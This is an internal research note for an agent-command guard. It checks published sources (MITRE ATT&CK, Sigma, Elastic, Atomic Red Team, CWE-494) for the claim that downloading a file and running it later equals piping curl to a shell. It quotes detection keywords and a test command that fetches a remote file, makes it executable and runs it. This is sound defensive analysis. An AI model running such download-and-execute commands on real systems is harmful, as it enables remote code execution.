# Download-then-run rewrite: is there a published source?

Date: 2026-12-03. Research only. No code changed.

## The question

`kavach/written_files.py` lines 77-79 and 124-128. When an agent saved a file with
`curl -o f URL`, `curl -O URL`, `wget URL` or `curl URL > f`, and later runs `f`, Kavach shows the
rules the text `curl -s URL | <interpreter>`. The pipe rules then block it
(`EXECUTOR-PREFILTER:curl-pipe-shell`, `kavach/ministers/prefilters.py` line 796).
The code says: "Running f later is the same act as `curl URL | sh`."
That equivalence is our own reading. Does a published source support it?

Short answer: **no source opened says the two are the same act.** Several sources list both forms
side by side. Two sources treat them as different. Several sources publish a **separate**
download-then-execute rule.

## 1. What each source says

### MITRE ATT&CK v20.1 (local: `/Users/ishani/Desktop/kavach-data/standards/enterprise-attack.json`, collection "Enterprise ATT&CK 20.1")

| Item | Exact wording | Both forms named together? | Verdict |
|---|---|---|---|
| T1105 Ingress Tool Transfer (v2.6) | "On Linux and macOS systems, a variety of utilities also exist, such as `curl`, `scp`, `sftp`, `tftp`, `rsync`, `finger`, and `wget`." | No. Download only. No execution, no pipe. | (c) |
| T1059.004 Unix Shell (v1.4) | "Adversaries may also leverage shell scripts to deliver and execute multiple commands on victims or as part of payloads used for persistence." | No. Neither form is named. | (c) |
| T1204.002 Malicious File (v1.6) | "An adversary may rely upon a user opening a malicious file in order to gain execution." | No. File form only (user opens a file). | (c) |
| AN0166 (DET0060, detects T1105) | "Shell-based tools (curl, wget, scp) initiate connections to external domains followed by creation of executable files on disk." | No. Download and file creation. No execution step. | (b), partial: download-to-file only |
| AN0993 (DET0349, detects **T1659 Content Injection**, not T1105) | "Detect curl/wget commands saving executable/script payloads to /tmp or /var/tmp followed by execution." Log channel: "execve: Execution of curl or wget writing files to /tmp/* followed by chmod or execution". | No. File form only. | (b): the closest direct download-then-execute analytic. Scoped to /tmp, /var/tmp. |
| AN0998 (DET0351, detects T1222.002) | "(4) Temporal correlation with subsequent file access or process execution from modified locations" | No. chmod chain. No download. | (c) |
| AN0821 (DET0294, detects T1204.002) | "User or desktop application writes a new file to ~/Downloads, /tmp, or mounted removable media followed by execve of a risky interpreter/loader (bash, sh, python, perl, php, node, curl\|wget piping to sh, ld.so, ...)" | **Yes, in one list.** The file form is the chain; "curl\|wget piping to sh" is one item in the list of risky executions. It does not say they are the same. Parent must be "a document viewer/browser". | Lists both; no equivalence. (b) for the file form, but its parent condition does not fit an agent. |
| AN2037 (DET0899, detects T1684 Social Engineering) — found by search | "Detects users executing commands copied from chats, tickets, or emails, including curl\|bash patterns, shell script launches from temp directories, ..." | **Yes, in one list.** Side by side. Not called the same. | Lists both; no equivalence. |

Licence: ATT&CK Terms of Use. Not re-opened here: NOT VERIFIED in this note.

### Sigma (local: `/Users/ishani/Desktop/kavach-data/standards/sigma`, rules under DRL 1.1 per `LICENSE` line 6)

| Rule | id, level, status | Exact wording / conditions | Verdict |
|---|---|---|---|
| Linux Shell Pipe to Shell (`rules/linux/process_creation/proc_creation_lnx_susp_pipe_shell.yml`) | 880973f3-9708-491c-a77b-2a35a1921158, medium, test | "Detects suspicious process command line that starts with a shell that executes something and finally gets piped into another shell". Tags `attack.t1140`. Falsepositives: "Legitimate software that uses these patterns". Requires `CommandLine|startswith` `sh -c ` or `bash -c `. Says nothing about saved files. | (c) for equivalence |
| Suspicious Download and Execute Pattern via Curl/Wget (`rules/linux/process_creation/proc_creation_lnx_curl_wget_exec_tmp.yml`) | a2d9e2f3-0f43-4c7a-bcd9-9acfc0d723aa, **high**, experimental | "Detects suspicious use of command-line tools such as curl or wget to download remote content - particularly scripts - into temporary directories (e.g., /dev/shm, /tmp), followed by immediate execution". Conditions, all on one command line: contains `/curl` or `/wget`; contains `/tmp/` or `/dev/shm/`; contains `sh -c`. Tags T1059.004, T1203. Falsepositives: "System update scripts using temporary files", "Installer scripts or automated provisioning tools". | **(b)**: a separate published download-then-execute rule. Single command line, temp dirs only. |
| Suspicious Activity in Shell Commands (`rules/linux/builtin/lnx_shell_susp_commands.yml`) | 2aa1440c-9ae9-4d92-84a7-a9e5f5e31695, **high**, test | Keywords include both `'wget * - http* \| sh'` and `'*wget *; chmod +x*'`, and `'*; chmod +x /tmp/*'`. Tag T1059.004. Falsepositives: "Unknown". | **Both forms in one rule, same level.** Still a list of keywords, not a statement that they are one act. Also (b) for `wget ...; chmod +x` on one line. |
| Potentially Suspicious Execution From Tmp Folder (`rules/linux/process_creation/proc_creation_lnx_susp_execution_tmp_folder.yml`) | 312b42b1-bded-4441-8b58-163a3af58775, medium, test | "Detects a potentially suspicious execution of a process located in the '/tmp/' folder". `Image|startswith: '/tmp/'`. | (b), weak: run-from-/tmp, no download link. |
| Shell Execution Of Process Located In Tmp Directory | 2fade0b6-7423-4835-9d4f-335b39b83867, high, test | "Detects execution of shells from a parent process located in a temporary (/tmp) directory" | (c) |

### Elastic detection-rules (local: `/Users/ishani/Desktop/kavach-data/standards/multistep-sources/elastic-detection-rules`, each rule `license = "Elastic License v2"`)

| Rule | id, severity | Exact wording / conditions | Verdict |
|---|---|---|---|
| File Downloaded by Curl/Wget and Piped to Interpreter (`rules/linux/execution_payload_downloaded_by_curl_wget_and_piped_to_interpreter.toml`) | 3ebdc01e-7788-4845-8e7a-c8a671ad46ea, medium | "This rule detects when a file is downloaded by curl or wget, and piped to an interpreter." Its query **excludes** the file form: `not (process.args in (... "--output", "-O") or process.args like ("--output*", "-o*", "--remote-name*") ...)`. | **Against (a).** Elastic's pipe rule deliberately leaves out saved-file downloads. |
| File Creation, Execution and Self-Deletion in Suspicious Directory (`rules/linux/execution_file_execution_followed_by_deletion.toml`) | 09bc6c90-7501-494d-b015-5d988dc3f233, high | "This rule monitors for the creation of a file, followed by its execution and self-deletion in a short timespan within a directory often used for malicious purposes by threat actors." Sequence (maxspan 1m): file created by curl/wget/... in /tmp, /dev/shm, /var/tmp, /run, /var/www ... → exec from those dirs → deletion. Techniques: Unix Shell, Ingress Tool Transfer, File Deletion. | (b): a separate multi-step rule. Needs the deletion step too. |
| Git Repository or File Download to Suspicious Directory | 70089609-c41a-438e-b132-5b3b43c5fc07, low | Sequence: git clone, or curl/wget with "github" → file created in /tmp, /var/tmp, /dev/shm. T1105. | (c): no execution step |
| Executable File Download via Wget (macOS) | 36755b43-a1f9-4f2c-9b61-6b240dd0e164, medium | Sequence: wget network → wget writes Mach-O header file to /tmp etc. T1105 and T1204.002. | (c): no execution step |

### MITRE CAR (local: `/Users/ishani/Desktop/kavach-data/standards/kg-sources/car-repo`, commit 1b922fe, Apache-2.0)

102 analytics. Those matching T1105/curl/wget are Windows only: CAR-2021-05-005 "BITSAdmin Download File", CAR-2021-05-006 and CAR-2021-05-007 (CertUtil), CAR-2013-07-001 "Suspicious Arguments". No Linux curl/wget pipe or download-then-run analytic. Verdict: (c).

### Atomic Red Team (local: `/Users/ishani/Desktop/kavach-data/standards/atomic-red-team/atomics`, MIT)

| Test | guid | Exact wording | Verdict |
|---|---|---|---|
| T1105 "Linux Download File and Run" | bdc373c5-e9cf-4563-8a7b-a9ba720a90f3 | "Utilize linux Curl to download a remote file, chmod +x it and run it." Command: `curl -sO #{remote_url}; chmod +x #{payload_name} \| bash #{payload_name}` | File form filed under **T1105**. |
| T1059.004 "Command-Line Interface" | d0c88567-803d-4dca-99b4-7ce65e7b257c | "Using Curl to download and pipe a payload to Bash." | Pipe form filed under **T1059.004**. |
| T1059.004 "Detecting pipe-to-shell" | fca246a8-a585-4f28-a2df-6495973976a1 | "The adversary may also take advantage of this BLIND install method and selectively running extra commands in the install script for those who DO pipe to bash and not for those who DO NOT." | **Against (a).** It says a server can tell the two apart and send different content. |

T1059.004 tests a2b35a63 (LinEnum) and 46274fc6 (SUID) also do `curl --output` then `chmod +x`, under T1059.004. So Atomic files the file form under both T1105 and T1059.004, and the pipe form under T1059.004. It never says they are the same act. Verdict: (c) for equivalence.

### CWE-494 (local: `/Users/ishani/Desktop/kavach-data/standards/cwec_latest.xml.zip`, CWE 5.0, 2026-10-28)

Description: "The product downloads source code or an executable from a remote location and executes the code without sufficiently verifying the origin and integrity of the code."
It has no extended description. It does not mention pipes or shells. The only curl mention is CVE-2021-22909 ("uses curl with \"-k\" (insecure) option").
Verdict: the wording covers **both** forms, because neither form verifies integrity. But it does not name either form. It is a weakness of "the product", not a detection rule. It is the nearest thing to support for (a): one weakness class for both. Note Kavach's curl-pipe-shell currently cites CWE-78, not CWE-494.

### OWASP, CISA

Not opened in this pass. NOT VERIFIED. No quote available.

## 2. Plain summary per source

- (a) same behaviour, stated: **none**.
- Both forms listed together, no equivalence stated: ATT&CK AN0821, AN2037; Sigma 2aa1440c. CWE-494 wording covers both without naming them.
- Evidence against (a): Elastic 3ebdc01e excludes `-o`/`-O`/`--output`; Atomic fca246a8 says a server can serve different content to pipe and non-pipe users.
- (b) separate download-then-execute rules: Sigma a2d9e2f3 (high, one command line, /tmp or /dev/shm); Sigma 2aa1440c keyword `*wget *; chmod +x*` (high, one line); ATT&CK AN0993 (saved to /tmp or /var/tmp, then execution; filed under T1659); Elastic 09bc6c90 (create → exec → delete, temp dirs).
- (c) neither: T1105, T1059.004, T1204.002 text, AN0166, AN0998, Sigma 880973f3, CAR.

Every (b) rule limits itself to temporary directories. Kavach's record covers any path, for example `./install.sh` in the project. No (b) rule covers that case.

## 3. Options for the owner

**Option A. Keep the rewrite, cite CWE-494.**
Source: CWE-494 Description, quoted above. It names one weakness, "downloads ... and executes ... without sufficiently verifying", for both forms.
Weakness: CWE-494 does not say the two are the same act. The rewrite then runs the pipe rule, which cites CWE-78 and Sigma 880973f3. Neither covers a saved file. Elastic 3ebdc01e and Atomic fca246a8 point the other way. This keeps our own reading in the middle.

**Option B. Replace the rewrite with a direct download-then-execute rule, checked on the written-files record.**
Cite ATT&CK AN0993: "Detect curl/wget commands saving executable/script payloads to /tmp or /var/tmp followed by execution." Its own conditions are: (1) curl or wget saved the file, (2) the path is in /tmp or /var/tmp, (3) the file is later run. The coordinator's record already holds (1) and the path. Check (2) and (3) against it.
Also citable for the same conditions: Sigma a2d9e2f3 (high; adds /dev/shm), Elastic 09bc6c90 (high; but needs a deletion step, so only partly fits).
Effect: download-then-run outside temp dirs is no longer covered by a cited rule. That is a real loss in coverage. The verdict level should follow the cited rule (Sigma a2d9e2f3 says high; AN0993 gives no level).

**Option C. Remove the rewrite; leave download-then-run to the context minister's report-only pattern.**
Support: no source states (a). Elastic 3ebdc01e keeps the forms apart. Effect: running a downloaded file is reported, not blocked, unless Option B is also adopted.

**Option D (combination of B and C).** Cite AN0993 / Sigma a2d9e2f3 for downloaded files run from temp dirs. Report-only for other paths. Every step then has a published rule, and nothing rests on the "same act" reading.

No option is recommended here beyond these quotes. The one firm finding: the sentence "Running f later is the same act as `curl URL | sh`" has no published source among those opened.
